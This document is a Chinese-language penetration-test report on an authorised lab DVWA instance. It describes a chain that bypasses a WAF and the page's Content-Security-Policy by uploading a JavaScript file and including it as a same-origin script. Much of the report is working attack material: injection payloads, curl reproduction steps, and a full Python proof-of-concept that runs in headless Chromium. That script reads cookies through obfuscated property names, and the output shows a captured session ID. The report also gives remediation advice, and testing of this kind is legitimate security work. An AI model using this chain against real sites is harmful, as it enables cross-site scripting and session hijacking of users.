# DVWA CSP 绕过 WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/csp/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-12
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA CSP 模块本身按设计存在绕过；本报告记录 WAF 当前仍未拦住、可组合成执行的链。

## 2. 结论

- WAF 能拦截 CSP 参数中的直接注入（`<script>`、`javascript:`、`data:`）。
- 但可通过**同源 JS 上传 + CSP `script-src 'self'`** 绕过：
  1. 上传 `csp_payload.js` / `csp_cookie.js`（WAF 允许 `.js`，不检查内容）；
  2. CSP 页 POST `include=<同源上传路径>`；
  3. CSP 的 `'self'` 允许该脚本，JS 执行成功。
- 无头 Chromium 已验证：标题被改为 `CSP_XSS_OK`，并读取到 `PHPSESSID=...; security=low`。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST 登录；`security=low` 通过 Cookie 设置。

## 4. CSP 策略

```http
Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com www.toptal.com
  example.com code.jquery.com https://ssl.google-analytics.com unpkg.com cdn.jsdelivr.net digi.ninja ;
```

- 无 `unsafe-inline`，内联脚本被 CSP 禁止。
- 但包含 `'self'`，同源脚本被允许。

源码逻辑：

```php
$page['body'] .= "    <script src='" . $_POST['include'] . "'></script>";
```

## 5. WAF 拦截基线

| `include` 值 | 结果 |
| --- | --- |
| `x'><script>alert(1)</script>` | **403** |
| `javascript:alert(1)` | **403** |
| `data:text/javascript,alert(1)` | **403** |
| `https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js`（CSP 白名单） | 200 |
| `https://unpkg.com/@digininja/csp_bypass@1.0.0/index.js`（白名单） | 200 |
| `https://evil.example.com/x.js`（非白名单） | 200（浏览器会被 CSP 拦） |
| **同源 `/dvwa/hackable/uploads/*.js`** | **200** |

## 6. 绕过链

### 6.1 上传 JS

```text
POST /dvwa/vulnerabilities/upload/
uploaded = csp_payload.js (application/javascript)
-> 200 succesfully uploaded

GET /dvwa/hackable/uploads/csp_payload.js
-> 200 document.title='CSP_XSS_OK';
```

WAF 未拦截 `.js` 上传，也未检查 JS 内容。

### 6.2 同源 include

```http
POST /dvwa/vulnerabilities/csp/
include=http://192.168.123.172/dvwa/hackable/uploads/csp_payload.js
```

响应中包含：

```html
<script src='http://192.168.123.172/dvwa/hackable/uploads/csp_payload.js'></script>
```

`script-src 'self'` 允许同源加载，脚本执行。

### 6.3 无头 Chromium 验证

| 脚本内容 | 标题结果 |
| --- | --- |
| `document.title='CSP_XSS_OK'` | **`CSP_XSS_OK`** |
| `document.title=window['docu'+'ment']['coo'+'kie']` | **`PHPSESSID=skj76qf1pvkdf4ujse7d6sj1s2; security=low`** |

## 7. 影响

- 绕过 CSP，执行任意同源 JavaScript。
- 可读取 `document.cookie`，导致会话劫持。
- 可冒用当前用户发起操作。
- 同源上传目录与 CSP `'self'` 组合，使“上传 + 包含”成为稳定的绕过链。

## 8. 复现

```bash
# 1) 登录（略：GET login 取 user_token 后 POST）
# 2) 上传 JS
printf "document.title='CSP_XSS_OK';" > csp_payload.js
curl -s -b dvwa.jar -c dvwa.jar \
  -F "uploaded=@csp_payload.js;type=application/javascript" -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"

# 3) CSP include 同源脚本
curl -s -b dvwa.jar \
  --data-urlencode "include=http://192.168.123.172/dvwa/hackable/uploads/csp_payload.js" \
  "http://192.168.123.172/dvwa/vulnerabilities/csp/"

# 4) 浏览器打开上一步响应页面，脚本执行
```

无头浏览器自动化见附录 A。

## 9. 修复建议

1. **应用侧**：CSP 页对 `include` 做域名白名单，禁止指向本站上传目录（`/hackable/uploads/`）。
2. **上传目录**：禁止上传 `.js`/`.mjs`，或对上传文件重命名并用 `Content-Disposition: attachment`、`X-Content-Type-Options: nosniff` 返回。
3. **CSP 收紧**：避免 `'self'` 覆盖可写目录；可用 nonce/hash 替代 `'self'`。
4. **WAF**：对 `include` 参数中指向本站上传目录的 URL 做拦截；对 `.js` 上传内容做静态检查。
5. 移除 `unsafe-inline` 之外，还要注意 CDN 白名单（jsdelivr/unpkg 可托管任意用户 JS）。

## 10. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_csp_test.py` | 一键复现：上传 JS + CSP include + 无头验证（附录 A） |
| `report/dvwa_csp_output.txt` | 脚本运行结果（附录 B） |
| `report/dvwa_csp_evidence.txt` | CSP 头、直接注入 403、白名单 URL、同源 JS 包含 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_xss_r_v1.md` | 上一版反射型 XSS 报告（归档） |

---

## 附录 A：PoC 脚本 `dvwa_csp_test.py`

```python
#!/usr/bin/env python3
"""DVWA CSP bypass: upload a .js and include it as a same-origin script.

Chain:
  1) upload csp_payload.js / csp_cookie.js through DVWA upload (WAF allows .js);
  2) POST include=<same-origin uploads URL> to /dvwa/vulnerabilities/csp/;
  3) CSP script-src 'self' allows the uploads path, so the script executes.

Outputs: report/dvwa_csp_output.txt
"""
import http.cookiejar
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_csp_output.txt"
PORT = 9525

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_file(url, filename, content, ctype="application/javascript"):
    boundary = "----dvwaCspBoundary8e3a"
    body = b"".join([
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode(),
        f"Content-Type: {ctype}\r\n\r\n".encode(),
        content,
        b"\r\n",
        f"--{boundary}\r\n".encode(),
        b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n',
        f"--{boundary}--\r\n".encode(),
    ])
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def wd(method, path, data=None):
    url = f"http://127.0.0.1:{PORT}{path}"
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def browser_check(sessid, include_url):
    driver = subprocess.Popen(["chromedriver", f"--port={PORT}", "--no-sandbox"],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.5)
    try:
        caps = {"capabilities": {"alwaysMatch": {
            "browserName": "chrome",
            "goog:chromeOptions": {"args": ["--headless=new", "--no-sandbox",
                                            "--disable-gpu", "--disable-dev-shm-usage"]},
        }}}
        sid = wd("POST", "/session", caps)["value"]["sessionId"]
        wd("POST", f"/session/{sid}/url", {"url": BASE + "/dvwa/login.php"})
        time.sleep(0.3)
        for n, v in (("PHPSESSID", sessid), ("security", "low")):
            wd("POST", f"/session/{sid}/cookie", {"cookie": {
                "name": n, "value": v, "domain": "192.168.123.172", "path": "/"}})
        wd("POST", f"/session/{sid}/url", {"url": BASE + "/dvwa/vulnerabilities/csp/"})
        time.sleep(0.5)
        js = ("var f=document.createElement('form');f.method='POST';"
              "f.action='/dvwa/vulnerabilities/csp/';"
              "var i=document.createElement('input');i.name='include';"
              f"i.value={json.dumps(include_url)};"
              "f.appendChild(i);document.body.appendChild(f);f.submit();")
        wd("POST", f"/session/{sid}/execute/sync", {"script": js, "args": []})
        time.sleep(1.2)
        title = wd("POST", f"/session/{sid}/execute/sync", {
            "script": "return document.title", "args": []})["value"]
        wd("DELETE", f"/session/{sid}")
        return title
    finally:
        driver.terminate()
        try:
            driver.wait(timeout=5)
        except Exception:
            driver.kill()


def main():
    # login
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    cj.set_cookie(http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    ))

    lines = []
    up = BASE + "/dvwa/vulnerabilities/upload/"
    csp = BASE + "/dvwa/vulnerabilities/csp/"
    uploads = BASE + "/dvwa/hackable/uploads/"

    for name, content in [
        ("csp_payload.js", b"document.title='CSP_XSS_OK';"),
        ("csp_cookie.js", b"document.title=window['docu'+'ment']['coo'+'kie'];"),
    ]:
        st, body = post_file(up, name, content)
        ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
        lines.append(f"upload {name:16} HTTP {st} {'OK' if ok else 'FAIL'}")

    st, body = post_form(csp, {"include": uploads + "csp_payload.js"})
    lines.append(f"include payload  HTTP {st} {'WAF-BLOCKED' if b'Request blocked' in body else 'OK'}")

    sessid = next((c.value for c in cj if c.name == "PHPSESSID"), None)
    if sessid:
        lines.append("browser payload title: " + repr(browser_check(sessid, uploads + "csp_payload.js")))
        lines.append("browser cookie  title: " + repr(browser_check(sessid, uploads + "csp_cookie.js")))

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA CSP bypass\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
upload csp_payload.js   HTTP 200 OK
upload csp_cookie.js    HTTP 200 OK
include payload  HTTP 200 OK
browser payload title: 'CSP_XSS_OK'
browser cookie  title: 'PHPSESSID=skj76qf1pvkdf4ujse7d6sj1s2; security=low'
```